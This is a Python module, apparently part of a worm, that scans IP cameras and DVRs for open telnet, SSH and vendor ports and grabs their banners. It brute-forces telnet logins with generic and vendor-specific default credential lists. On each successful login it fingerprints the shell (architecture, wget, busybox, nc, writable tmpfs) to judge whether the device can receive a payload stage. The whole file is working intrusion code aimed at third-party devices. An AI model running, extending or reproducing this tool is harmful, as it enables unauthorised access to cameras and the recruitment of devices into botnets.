#!/usr/bin/env python3
"""Service discovery and shell access on camera hosts.

Checks the vendor ports, grabs banners, tries a short vendor-specific list of
telnet pairs and, on success, records what the shell can do (`uname -m`,
busybox, wget, tmpfs). The result tells whether a device can take a stage.
"""
import json
import re
import socket
from base64 import b64encode
from http.client import HTTPConnection
from urllib.parse import urlsplit

from worm.agent import Telnet

PORTS = {23: "telnet", 2323: "telnet", 22: "ssh", 8899: "onvif",
         34567: "dvr"}

GENERIC = [("root", "root"), ("admin", "admin"), ("admin", "12345"),
           ("root", ""), ("admin", ""), ("root", "pass")]
VENDOR = {
    "xm": [("root", "xmhdipc"), ("admin", "admin"), ("admin", "12345")],
    "xiong": [("root", "xmhdipc"), ("admin", "admin")],
    "dahua": [("admin", "admin"), ("888888", "888888")],
    "hik": [("admin", "admin"), ("admin", "12345")],
    "icatch": [("root", "icatch"), ("admin", "admin")],
    "vivotek": [("root", "vizxv")],
    "nuuo": [("admin", "admin")],
    "dvr": [("admin", "admin"), ("root", "root")],
}
CAPS_CMDS = [
    ("arch", "uname -m 2>/dev/null; uname -s 2>/dev/null"),
    ("tools", "for t in busybox wget curl base64 openssl nc python3; do "
              "command -v $t >/dev/null 2>&1 && echo $t; done"),
    ("uid", "id -u 2>/dev/null"),
    ("tmp", "for d in /dev/shm /tmp /var/tmp; do [ -w $d ] && echo $d; done"),
    ("cpu", "head -3 /proc/cpuinfo 2>/dev/null"),
]


def open_socket(host, port, timeout=4.0, proxy=""):
    """Direct TCP, or through an HTTP proxy when the host has no v4 route."""
    if not proxy:
        return socket.create_connection((host, port), timeout)
    parts = urlsplit(proxy)
    conn = HTTPConnection(parts.hostname, parts.port or 80, timeout=timeout)
    headers = {}
    if parts.username:
        token = b64encode(f"{parts.username}:{parts.password or ''}".encode()).decode()
        headers["Proxy-Authorization"] = "Basic " + token
    conn.set_tunnel(host, port, headers=headers)
    conn.connect()
    conn.sock.settimeout(timeout)
    return conn.sock


def scan(host, ports=None, timeout=2.0, proxy=""):
    """Open ports with the first bytes the service sends."""
    found = []
    for port in ports or PORTS:
        try:
            sock = open_socket(host, port, timeout, proxy)
        except OSError:
            continue
        banner = ""
        try:
            sock.settimeout(1.5)
            banner = sock.recv(128).decode("utf-8", "replace").strip()
        except OSError:
            pass
        found.append((port, banner[:120]))
        sock.close()
    return found


def pairs_for(cam):
    text = " ".join(str(cam[k] or "") for k in ("label", "kind", "svc_banner")).lower()
    for key, creds in VENDOR.items():
        if key in text:
            return creds + [c for c in GENERIC if c not in creds]
    return GENERIC


def caps_of(shell):
    out = {}
    for key, command in CAPS_CMDS:
        out[key] = shell.run(command, 6).strip()
    return out


def login(host, port, pairs, tries=3, timeout=6, proxy=""):
    """Try telnet pairs, return (user, pass, shell) on the first success."""
    for user, password in pairs[:tries]:
        try:
            shell = Telnet(host, port, timeout, sock=open_socket(host, port, timeout, proxy))
        except OSError:
            continue
        try:
            if shell.login(user, password):
                return user, password, shell
        except OSError:
            pass
        shell.close()
    return None, None, None


def probe(cam, ports=None, tries=3, proxy=""):
    """Full pass over one host: ports, banners, telnet, capabilities."""
    found = scan(cam["host"], ports, proxy=proxy)
    svc = ",".join(f"{p}/{PORTS.get(p, '?')}" for p, _ in found)
    banner = " | ".join(b for _, b in found if b)[:200]
    if not found:
        return {"svc": "", "banner": "", "shell": 0, "caps": "{}",
                "result": "no ports"}
    telnet_ports = [p for p, b in found
                    if PORTS.get(p) == "telnet" or "login:" in b.lower()]
    if not telnet_ports:
        return {"svc": svc, "banner": banner, "shell": 0, "caps": "{}",
                "result": "no telnet"}
    for port in telnet_ports:
        user, password, shell = login(cam["host"], port, pairs_for(cam), tries, proxy=proxy)
        if shell:
            try:
                caps = caps_of(shell)
            finally:
                shell.close()
            caps["port"] = port
            caps["user"] = user
            caps["password"] = password
            return {"svc": svc, "banner": banner, "shell": 1,
                    "caps": json.dumps(caps, ensure_ascii=False), "result": f"{user}@{port}"}
    return {"svc": svc, "banner": banner, "shell": 0, "caps": "{}",
            "result": "no creds"}


def text(value, key=""):
    """Safe getter for caps json."""
    try:
        data = json.loads(value or "{}")
    except ValueError:
        return ""
    return str(data.get(key, ""))


def has_stage(caps):
    """Can this box take a shell stage: sh tool and a writable tmpfs."""
    tools = text(caps, "tools").split()
    tmp = text(caps, "tmp").split()
    fetcher = any(t in tools for t in ("busybox", "wget", "curl"))
    return bool(fetcher and tmp and re.search(r"\d", text(caps, "uid")))
